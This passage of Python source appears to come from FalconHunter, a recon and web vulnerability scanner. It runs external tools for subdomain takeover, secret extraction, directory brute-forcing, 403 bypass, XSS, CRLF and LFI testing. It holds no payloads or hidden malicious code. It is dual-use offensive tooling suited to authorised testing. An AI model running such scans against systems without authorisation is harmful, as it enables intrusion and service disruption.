        logger.warning(f"{color.RED}(!) Config file not found, using defaults{color.END}")
        return dict(_DEFAULT_CONFIG)
    if not isinstance(config, dict):
        logger.warning(f"{color.RED}Config file is empty or invalid; using defaults{color.END}")
        return dict(_DEFAULT_CONFIG)
    return config


def update_tool():
    """Self-update FalconHunter by pulling the latest changes from the upstream git repo.

    Mirrors the UX of `subfinder -up` / `nuclei -up`: detect the install
    directory, fast-forward the working tree, and report what changed.
    """
    repo_dir = os.path.dirname(os.path.abspath(__file__))
    print(f"{color.GREEN}(+) Updating FalconHunter in {repo_dir}{color.END}")

    if not os.path.isdir(os.path.join(repo_dir, ".git")):
        print(f"{color.RED}(-) Not a git checkout — clone the repo to use -up{color.END}")
        print(f"    git clone https://github.com/octayus/FalconHunter {repo_dir}")
        return False

    if not shutil.which("git"):
        print(f"{color.RED}(-) git not found in PATH — cannot self-update{color.END}")
        return False

    try:
        head_before = subprocess.run(
            ["git", "-C", repo_dir, "rev-parse", "HEAD"],
            capture_output=True, text=True, timeout=30,
        ).stdout.strip()

        p = subprocess.run(
            ["git", "-C", repo_dir, "pull", "--ff-only"],
            capture_output=True, text=True, timeout=120,
        )
        if p.returncode != 0:
            print(f"{color.RED}(-) git pull failed:{color.END}\n{p.stderr.strip() or p.stdout.strip()}")
            return False

        head_after = subprocess.run(
            ["git", "-C", repo_dir, "rev-parse", "HEAD"],
            capture_output=True, text=True, timeout=30,
        ).stdout.strip()

        if head_before == head_after:
            print(f"{color.SKY_BLUE}(i) FalconHunter is already up to date ({head_after[:7]}){color.END}")
        else:
            print(f"{color.GREEN}(+) Updated {head_before[:7]} → {head_after[:7]}{color.END}")
            log = subprocess.run(
                ["git", "-C", repo_dir, "log", "--oneline", f"{head_before}..{head_after}"],
                capture_output=True, text=True, timeout=30,
            ).stdout.strip()
            if log:
                print(log)
        return True
    except subprocess.TimeoutExpired:
        print(f"{color.RED}(-) git pull timed out{color.END}")
        return False
    except Exception as e:
        print(f"{color.RED}(-) Update failed: {e}{color.END}")
        return False


def check_tools():
    """Check required and optional CLI tools."""
    required = ["subfinder", "httpx", "waybackurls", "anew"]
    optional = [
        "gau", "gf", "cnfinder", "BadAuth0", "mantra", "jsluice", "depfusion", "katana",
        "nuclei", "s3scanner", "aws_extractor", "ffuf",
        "corsy", "crlfuzz", "dirsearch", "bypass-403", "kr",
        "dalfox", "openredirex", "paramspider", "secretfinder",
        "trufflehog", "amass", "dnsx", "waymore",
        "wafw00f", "gowitness", "arjun",
    ]

    print("\n=== Required Tools ===")
    missing_required = []
    for name in required:
        if tool_path(name):
            print(f"  [+] {name}")
        else:
            print(f"  [!] {name}  MISSING")
            missing_required.append(name)

    print("\n=== Optional Tools ===")
    missing_optional = []
    for name in optional:
        if tool_path(name):
            print(f"  [+] {name}")
        else:
            print(f"  [-] {name}  not found")
            missing_optional.append(name)

    print()
    if missing_required:
        print(f"[!] {len(missing_required)} required tool(s) missing — scans will fail: {', '.join(missing_required)}")
    elif not missing_optional:
        print("[+] All tools found.")
    else:
        print(f"[i] {len(missing_optional)} optional tool(s) not installed (modules using them will be skipped).")

    return len(missing_required) == 0


class ScanState:
    """Phase checkpoints in <output>/.scan_state.json. Always recorded, so any
    interrupted scan can be continued with --resume."""

    def __init__(self, output_dir: str, resume: bool = False):
        self._path = os.path.join(output_dir, ".scan_state.json")
        self._state: dict = {}
        self._lock = threading.Lock()
        if resume and os.path.isfile(self._path):
            try:
                with open(self._path, "r", encoding="utf-8") as f:
                    self._state = json.load(f)
                logger.info(f"{color.SKY_BLUE}(i) Resuming scan — {sum(self._state.values())} phase(s) already done{color.END}")
            except (OSError, ValueError):
                self._state = {}
        else:
            self._save()

    def is_done(self, phase: str) -> bool:
        return self._state.get(phase, False)

    def mark_done(self, phase: str):
        with self._lock:
            self._state[phase] = True
            self._save()

    def _save(self):
        try:
            with open(self._path, "w", encoding="utf-8") as f:
                json.dump(self._state, f, indent=2)
        except OSError as e:
            logger.debug(f"Failed to write scan state: {e}")


def generate_summary(output_file: str, domains: str):
    """Write summary.json to the output directory with counts per category."""
    def _json_list(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                data = json.load(f)
            return data if isinstance(data, list) else []
        except (OSError, ValueError):
            return []

    out_path = lambda *p: os.path.join(output_file, *p)
    summary = {
        "generated_at": date.now().strftime("%Y-%m-%d %H:%M:%S"),
        "domains_file": domains,
        "subdomains_found": count_lines(out_path("hosts", "subs.txt")),
        "alive_hosts": count_lines(out_path("hosts", "alive-hosts.txt")),
        "total_urls": count_lines(out_path("urls", "all-urls.txt")),
        "js_files": count_lines(out_path("urls", "js-files.txt")),
        "leaked_docs": count_lines(out_path("urls", "leaked-docs.txt")),
        "subdomain_takeovers": len(_json_list(out_path("vuln", "takeovers.json"))),
        "email_vuln_domains": sum(
            1 for r in _json_list(out_path("vuln", "missing-dmarc.json"))
            if isinstance(r, dict) and r.get("status") == "Vulnerable"),
    }

    findings = {}
    for name, rel in [
        ("nuclei",              ("vuln", "nuclei-output.txt")),
        ("nuclei_dast",         ("vuln", "nuclei-dast-output.txt")),
        ("dalfox_xss",          ("vuln", "dalfox-xss.txt")),
        ("open_redirects",      ("vuln", "open-redirects.txt")),
        ("cors",                ("vuln", "cors.txt")),
        ("crlf",                ("vuln", "crlf.txt")),
        ("secrets",             ("vuln", "secrets.txt")),
        ("403_bypass",          ("vuln", "403-bypass.txt")),
        ("lfi",                 ("vuln", "lfi-traversal.txt")),
        ("jsluice_secrets",     ("urls", "jsluice-secrets.txt")),
        ("depfusion_claimable", ("urls", "depfusion", "claimable.txt")),
        ("aws_extractor",       ("vuln", "aws-extractor.txt")),
        ("ffuf",                ("vuln", "ffuf-output.txt")),
        ("api_endpoints",       ("vuln", "api-endpoints.txt")),
        ("waf",                 ("vuln", "waf.txt")),
    ]:
        c = count_lines(out_path(*rel))
        if c:
            findings[name] = c
    summary["findings"] = findings

    out = out_path("summary.json")
    with open(out, "w", encoding="utf-8") as f:
        json.dump(summary, f, indent=2)

    logger.info(f"{color.GREEN}[+] Summary saved → {out}{color.END}")
    logger.info(
        f"{color.GREEN}    Subs: {summary['subdomains_found']} | "
        f"Alive: {summary['alive_hosts']} | "
        f"URLs: {summary['total_urls']} | "
        f"Takeovers: {summary['subdomain_takeovers']}{color.END}"
    )
    return out


def done():
    print(
        rf"""{color.GREEN}
  ________            _____                     _         ____                        ______                __   __               __      __   _____
 /_  __/ /_  ___     / ___/_________ _____     (_)____   / __ \____  ____  ___       / ____/___  ____  ____/ /  / /   __  _______/ /__   / /  |__  /
  / / / __ \/ _ \    \__ \/ ___/ __ `/ __ \   / / ___/  / / / / __ \/ __ \/ _ \     / / __/ __ \/ __ \/ __  /  / /   / / / / ___/ //_/  / /    /_ <
 / / / / / /  __/   ___/ / /__/ /_/ / / / /  / (__  )  / /_/ / /_/ / / / /  __/    / /_/ / /_/ / /_/ / /_/ /  / /___/ /_/ / /__/ ,<     \ \  ___/ /
/_/ /_/ /_/\___/   /____/\___/\__,_/_/ /_/  /_/____/  /_____/\____/_/ /_/\___(_)   \____/\____/\____/\__,_/  /_____/\__,_/\___/_/|_|     \_\/____/
   {color.END}

"""
    )


def main():
    parser = argparse.ArgumentParser(
        description="Web Application Vulnerability Scanner"
    )
    parser.add_argument(
        "-d", "--domains", help="Path to file containing list of domains"
    )
    parser.add_argument(
        "-s", "--single", metavar="DOMAIN",
        help="Single target domain (written to a temp file; alternative to -d)",
    )
    parser.add_argument("-o", "--output", help="Output directory name")
    parser.add_argument(
        "-c", "--config", default="config.yaml", help="Path to config file"
    )
    parser.add_argument(
        "--all", dest="run_all", action="store_true",
        help="Enable ALL optional modules (nuclei, mantra, ffuf, cors, crlf, dirsearch, 403, api, xss, redirect, secrets, waf, screenshot, params, lfi)",
    )
    parser.add_argument(
        "--skip", metavar="MODULES",
        help="Comma-separated list of modules to skip even when --all is set (e.g. --skip ffuf,dirsearch)",
    )
    parser.add_argument(
        "--resume", action="store_true",
        help="Resume an interrupted scan — skip phases already completed in the output directory",
    )
    parser.add_argument(
        "--nuclei",
        action="store_true",
        help="Run Nuclei scans (optional)",
    )
    parser.add_argument(
        "-mantra", "--mantra",
        dest="mantra",
        action="store_true",
        help="Run mantra for JS secret extraction (heavy; jsluice runs by default instead)",
    )
    parser.add_argument(
        "-e", "--email", help="Email to test for auth0 misconfigurations"
    )
    parser.add_argument(
        "--ffuf",
        action="store_true",
        help="Run ffuf directory fuzzing on alive hosts (optional)",
    )
    parser.add_argument(
        "--wordlist",
        help="Path to wordlist for ffuf directory fuzzing",
    )
    parser.add_argument(
        "--cors",
        action="store_true",
        help="Run CORS misconfiguration scan (requires corsy)",
    )
    parser.add_argument(
        "--crlf",
        action="store_true",
        help="Run CRLF injection scan (requires crlfuzz)",
    )
    parser.add_argument(
        "--dirsearch",
        action="store_true",
        help="Run directory discovery with dirsearch (optional)",
    )
    parser.add_argument(
        "--dirsearch-wordlist",
        help="Path to wordlist for dirsearch",
    )
    parser.add_argument(
        "--403",
        dest="bypass_403",
        action="store_true",
        help="Run 403 bypass checks (requires bypass-403)",
    )
    parser.add_argument(
        "--api",
        action="store_true",
        help="Run API endpoint discovery (requires kr or ffuf)",
    )
    parser.add_argument(
        "--api-wordlist",
        help="Path to wordlist for API discovery",
    )
    parser.add_argument(
        "--xss",
        action="store_true",
        help="Test XSS parameters with dalfox (requires dalfox)",
    )
    parser.add_argument(
        "--redirect",
        action="store_true",
        help="Test open redirect parameters with openredirex (requires openredirex)",
    )
    parser.add_argument(
        "--secrets",
        action="store_true",
        help="Extract secrets from JS files with secretfinder + trufflehog",
    )
    parser.add_argument(
        "--waf",
        action="store_true",
        help="Detect WAFs on alive hosts with wafw00f (optional)",
    )
    parser.add_argument(
        "--screenshot",
        action="store_true",
        help="Capture screenshots of alive hosts with gowitness (optional)",
    )
    parser.add_argument(
        "--params",
        action="store_true",
        help="Discover hidden parameters with arjun (optional)",
    )
    parser.add_argument(
        "--lfi",
        action="store_true",
        help="Test LFI/path-traversal payloads on extracted parameter URLs (optional)",
    )
    parser.add_argument(
        "--cleanup-only",
        action="store_true",
        help="Run only the cleanup process on existing output directory",
    )
    parser.add_argument(
        "--check-tools",
        action="store_true",
        help="Check for required/optional CLI tools in PATH and exit (see docs for tool list)",
    )
    parser.add_argument(
        "-up", "--update",
        action="store_true",
        help="Update FalconHunter to the latest version from the upstream repo and exit",
    )
    args = parser.parse_args()

    if args.update:
        update_tool()
        return

    if args.check_tools:
        check_tools()
        return

    print(banner)

    # --all: enable every optional module
    skip_set = {m.strip().lower() for m in (args.skip or "").split(",") if m.strip()}
    if args.run_all:
        for attr, mod in [
            ("nuclei",     "nuclei"),
            ("mantra",     "mantra"),
            ("ffuf",       "ffuf"),
            ("cors",       "cors"),
            ("crlf",       "crlf"),
            ("dirsearch",  "dirsearch"),
            ("bypass_403", "403"),
            ("api",        "api"),
            ("xss",        "xss"),
            ("redirect",   "redirect"),
            ("secrets",    "secrets"),
            ("waf",        "waf"),
            ("screenshot", "screenshot"),
            ("params",     "params"),
            ("lfi",        "lfi"),
        ]:
            if mod not in skip_set:
                setattr(args, attr, True)

    config = load_config(args.config)

    # Env vars take priority over config.yaml values
    def _setting(env, section, key):
        return os.environ.get(env, "").strip() or config.get(section, {}).get(key, "")

    notifier = TelegramNotify(
        _setting("TELEGRAM_TOKEN", "telegram", "token"),
        _setting("TELEGRAM_CHAT_ID", "telegram", "chat_id"),
        discord_webhook=_setting("DISCORD_WEBHOOK_URL", "discord", "webhook_url"),
        slack_webhook=_setting("SLACK_WEBHOOK_URL", "slack", "webhook_url"),
    )

    if args.cleanup_only:
        if not args.output:
            logger.error(f"{color.RED}Error: Output directory (-o) must be specified for cleanup{color.END}")
            return
        try:
            Cleanup(args.output, config).cleanup()
            notifier.notify(message="(+) Cleanup process completed")
        except Exception:
            logger.exception("Failed during cleanup")
            notifier.notify(message="(-) Cleanup process failed")
        return

    if not (args.domains or args.single) or not args.output:
        logger.error(
            f"{color.RED}Error: Both domains (-d or -s) and output (-o) must be specified for scanning{color.END}")
        return

    label = args.domains or args.single
    try:
        raw = read_lines(args.domains) if args.domains else [args.single]
    except OSError as e:
        logger.error(f"{color.RED}(-) Could not read domains input '{args.domains}': {e}{color.END}")
        return
    hosts = normalize_domains(raw)
    if not hosts:
        logger.error(f"{color.RED}(-) No valid domains in input '{label}'{color.END}")
        return

    # Child tools get a normalized on-disk copy. This also makes `-d <(echo foo)`
    # (/dev/fd/N), /dev/stdin and named pipes work: children can't open this
    # process's file descriptors.
    fd, domains = tempfile.mkstemp(prefix="falcon-domains-", suffix=".txt")
    with os.fdopen(fd, "w", encoding="utf-8") as f:
        f.write("\n".join(hosts) + "\n")
    logger.info(f"{color.GREEN}(+) {len(hosts)} target domain(s) loaded{color.END}")
    try:
        run_scan(args, config, notifier, domains, label)
    finally:
        os.unlink(domains)


def run_scan(args, config, notifier, domains, label):
    output_file = args.output
    os.makedirs(output_file, exist_ok=True)
    state = ScanState(output_file, resume=args.resume)

    def notify(msg):
        notifier.notify(message=msg)

    def phase(name, fn):
        """Run a phase unless --resume says it's done. It is only marked done if
        it finished without raising, so --resume retries crashed phases."""
        if state.is_done(name):
            logger.info(f"{color.SKY_BLUE}(i) Skipping completed phase: {name}{color.END}")
            return
        try:
            fn()
        except Exception:
            logger.exception(f"Failed during phase: {name}")
            notify(f"(-) {name} failed")
            return
        state.mark_done(name)

    def run_parallel(jobs, workers):
        with concurrent.futures.ThreadPoolExecutor(max_workers=max(1, workers)) as ex:
            for fut in [ex.submit(job) for job in jobs]:
                fut.result()

    notify(f"(+) Scan for {label} Started at {date.now().strftime('%Y-%m-%d %H:%M:%S')}\n Path:{os.getcwd()}")

    # -- Core phases --------------------------------------------------------
    def run_dirs():
        MakeDirectories(output_file).mk_dirs()
        notify("(+) Directories created successfully")

    def run_subdomains():
        collector = SubdomainsCollector(domains, output_file)
        collector.subfinder_subs()
        collector.probe()
        notify("(+) Subdomain collection completed")

    def run_email():
        finder = DmarcFinder(domains, output_file)
        finder.validate_domains()
        finder.check_zone_transfer()
        notify("(+) Email security + zone transfer check completed")

    def run_takeovers():
        takeover = SubdomainTakeOver(domains, output_file, args.email or "")
        takeover.get_cname()
        takeover.test_takeover()
        takeover.auth0()
        try:
            with open(os.path.join(output_file, "vuln", "takeovers.json"), encoding="utf-8") as f:
                count = len(json.load(f))
        except (OSError, ValueError):
            count = 0
        notify(f"[!] {count} subdomain takeover(s) found!" if count
               else "(+) Subdomain takeover tests completed — no takeovers found")

    def run_buckets():
        BucketFinder(domains, output_file).buckets_cli()
        notify("(+) BucketFinder scan completed")

    def run_urls():
        finder = UrlFinder(domains, output_file)
        finder.collect_urls()
        finder.extract_js_files()
        BucketFinder(domains, output_file).aws_extractor()
        finder.extract_documents()
        finder.extract_js_data_with_jsluice()
        finder.dependency_confusion_depfusion()
        if args.mantra:
            finder.extract_js_data_with_mantra()
        notify("(+) URL scan completed")

    phase("dirs", run_dirs)
    phase("subdomains", run_subdomains)
    # These only need the subdomain results; URL collection is the long pole,
    # so the rest runs alongside it.
    run_parallel([
        lambda: phase("email", run_email),
        lambda: (phase("takeovers", run_takeovers), phase("buckets", run_buckets)),
        lambda: phase("urls", run_urls),
    ], 3)

    # -- Optional modules ---------------------------------------------------
    def nuclei():
        n = Nuclei(domains, output_file, config.get("nuclei", {}))
        n.basic_nuclei()
        n.dast_nuclei()
        notify("(+) Nuclei scan completed")

    def ffuf():
        fc = config.get("ffuf", {})
        DirFuzzer(output_file, args.wordlist or fc.get("wordlist", ""), fc.get("threads", 40),
                  fc.get("timeout", 10), fc.get("match_codes", "200,204,301,302,307,401,403")).fuzz()
        notify("(+) Directory fuzzing completed")

    def dirsearch():
        dc = config.get("dirsearch", {})
        DirectoryFuzzer(output_file, args.dirsearch_wordlist or dc.get("wordlist", ""),
                        dc.get("threads", 25), dc.get("extensions", "php,html,js,txt,json,xml,bak,zip")).fuzz()
        notify("(+) dirsearch completed")

    def api():
        ApiDiscovery(output_file, args.api_wordlist or config.get("api_discovery", {}).get("wordlist", "")).discover()
        notify("(+) API discovery completed")

    def secrets():
        scanner = SecretScanner(output_file)
        scanner.secretfinder()
        scanner.trufflehog()
        notify("(+) Secret scanning completed")

    def simple(fn, msg):
        def _run():
            fn()
            notify(msg)
        return _run

    # Brute-forcers hammer the same hosts with thousands of requests, so they
    # run one after another; everything else runs in parallel next to them.
    host_bruteforce = [(name, fn) for flag, name, fn in [
        (args.ffuf,       "ffuf",       ffuf),
        (args.dirsearch,  "dirsearch",  dirsearch),
        (args.api,        "api",        api),
        (args.bypass_403, "bypass_403", simple(lambda: FourOhThreeBypasser(output_file).bypass(), "(+) 403 bypass completed")),
        (args.params,     "params",     simple(lambda: ParameterDiscovery(output_file).discover(), "(+) Parameter discovery completed")),
    ] if flag]
    independent = [(name, fn) for flag, name, fn in [
        (args.nuclei,     "nuclei",     nuclei),
        (args.cors,       "cors",       simple(lambda: CorsScanner(output_file).scan(), "(+) CORS scan completed")),
        (args.crlf,       "crlf",       simple(lambda: CrlfScanner(output_file).scan(), "(+) CRLF scan completed")),
        (args.xss,        "xss",        simple(lambda: DalfoxScanner(output_file).scan(), "(+) Dalfox XSS scan completed")),
        (args.redirect,   "redirect",   simple(lambda: OpenRedirectScanner(output_file).scan(), "(+) Open redirect scan completed")),
        (args.secrets,    "secrets",    secrets),
        (args.waf,        "waf",        simple(lambda: WafDetector(output_file).detect(), "(+) WAF detection completed")),
        (args.screenshot, "screenshot", simple(lambda: ScreenshotCapture(output_file).capture(), "(+) Screenshots captured")),
        (args.lfi,        "lfi",        simple(lambda: LFIScanner(output_file).scan(), "(+) LFI/path-traversal scan completed")),
    ] if flag]

    jobs = [lambda n=name, f=fn: phase(n, f) for name, fn in independent]
    if host_bruteforce:
        jobs.append(lambda: [phase(n, f) for n, f in host_bruteforce])
    if jobs:
        workers = int(config.get("max_parallel_modules", 4))
        logger.info(f"{color.GREEN}(+) Running {len(independent) + len(host_bruteforce)} optional module(s), "
                    f"up to {workers} at a time{color.END}")
        run_parallel(jobs, workers)

    try:
        generate_summary(output_file, label)
        if config.get("cleanup", {}).get("enabled", True):
            Cleanup(output_file, config).cleanup()
        done()
        notify("(+) Web Application Vulnerability Scan Completed")
        logger.info("Web Application Vulnerability Scan Completed")
    except Exception:
        logger.exception("Failed during final scan steps")
        notify("(-) Web Application Vulnerability Scan failed to complete")


if __name__ == "__main__":
    main()
